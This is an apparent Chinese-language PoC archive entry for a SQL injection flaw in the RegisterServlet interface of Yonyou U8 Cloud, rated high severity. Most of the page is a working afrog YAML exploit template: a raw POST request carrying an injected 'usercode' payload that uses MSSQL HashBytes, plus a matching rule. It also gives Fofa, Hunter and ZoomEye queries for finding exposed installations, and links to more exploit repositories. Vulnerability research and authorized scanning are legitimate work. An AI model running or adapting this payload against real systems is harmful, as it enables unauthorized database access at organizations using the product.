---
title: 'yonyou-u8-cloud-registerservlet-sqli: 用友 u8-cloud RegisterServlet SQL注入漏洞'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: 用友U8 Cloud
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-cloud-registerservlet-sqli.yaml
biupoc_url: https://poc.biu.life/ti/n3ildfZCETmr7Zm5nbs3hY-Ga3VumHbBv7YkT7oykfbcY_MnZfkkiUG33kOfBoFfjc7kFRfgYPkiKBCgLrgpZeqCWsO2IOp2D--u2lGdCmTK29pEtR-rcFzE-i-tJ4k
references:
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-registerservlet-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-cloud%20RegisterServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/4264
- https://juejin.cn/post/7317844669228302371
- https://cn-sec.com/archives/2200877.html
- https://github.com/ibaiw/2024Hvv/blob/main/%E7%94%A8%E5%8F%8Bu8-cloud%20RegisterServlet%20SQL%E6%B3%A8%E5%85%A5.md
- https://cloud.baidu.com/article/2774217
- https://www.ihonker.com/thread-32826-1-1.html
---

# yonyou-u8-cloud-registerservlet-sqli: 用友 u8-cloud RegisterServlet SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/n3ildfZCETmr7Zm5nbs3hY-Ga3VumHbBv7YkT7oykfbcY_MnZfkkiUG33kOfBoFfjc7kFRfgYPkiKBCgLrgpZeqCWsO2IOp2D--u2lGdCmTK29pEtR-rcFzE-i-tJ4k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：用友U8 Cloud
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 U8 Cloud产品RegisterServlet接口处存在SQL注入漏洞，攻击者可通过该漏洞获取数据库权限。Fofa: title="u8c" || app="用友-U8-Cloud"Hunter: title="u8c" || app.name="用友 U8 Cloud"ZoomEye: app:"用友U8 Cloud"

## PoC

```yaml
id: yonyou-u8-cloud-registerservlet-sqli

info: 
  name: 用友 u8-cloud RegisterServlet SQL注入漏洞
  author: Y3y1ng
  severity: critical
  verified: true
  description: |
    用友 U8 Cloud产品RegisterServlet接口处存在SQL注入漏洞，攻击者可通过该漏洞获取数据库权限。
    Fofa: title="u8c" || app="用友-U8-Cloud"
    Hunter: title="u8c" || app.name="用友 U8 Cloud"
    ZoomEye: app:"用友U8 Cloud"
  reference:
    - https://security.yonyou.com/#/noticeInfo?id=421
    - https://mp.weixin.qq.com/s/K9zT2z5Vhyuw9c9gZhH2hw
  tags: yonyou,u8,sqli
  created: 2023/12/08

set:
  r1: randomInt(10000,99999)
  hostname: request.url.host
  
rules:
  r0:
    request:
      raw: |
        POST /servlet/RegisterServlet HTTP/1.1
        Host: {{hostname}}
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_8_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/54.0.2866.71 Safari/537.36
        Connection: close
        Content-Length: 85
        Accept: */*
        Accept-Language: en
        Content-Type: application/x-www-form-urlencoded
        X-Forwarded-For: 127.0.0.1
        Accept-Encoding: gzip

        usercode=1' and substring(sys.fn_sqlvarbasetostr(HashBytes('MD5','{{r1}}')),3,32)>0-- 
    expression: | 
      response.status == 200 && response.body.bcontains(bytes(md5(string(r1))))
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-u8-cloud-registerservlet-sqli-用友-u8-cloud-registerservlet-sql注入漏洞.yaml`](../../pocs/2025/2025_yonyou-u8-cloud-registerservlet-sqli-用友-u8-cloud-registerservlet-sql注入漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-u8-cloud-registerservlet-sqli.yaml
- https://github.com/Co5mos/nuclei-tps/blob/main/http/vulnerabilities/yonyou/yonyou-u8-registerservlet-sqli.yaml
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BU8-cloud%20RegisterServlet%E6%8E%A5%E5%8F%A3%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://stack.chaitin.com/poc/detail/4264
- https://juejin.cn/post/7317844669228302371
- https://cn-sec.com/archives/2200877.html
- https://github.com/ibaiw/2024Hvv/blob/main/%E7%94%A8%E5%8F%8Bu8-cloud%20RegisterServlet%20SQL%E6%B3%A8%E5%85%A5.md
- https://cloud.baidu.com/article/2774217
- https://www.ihonker.com/thread-32826-1-1.html
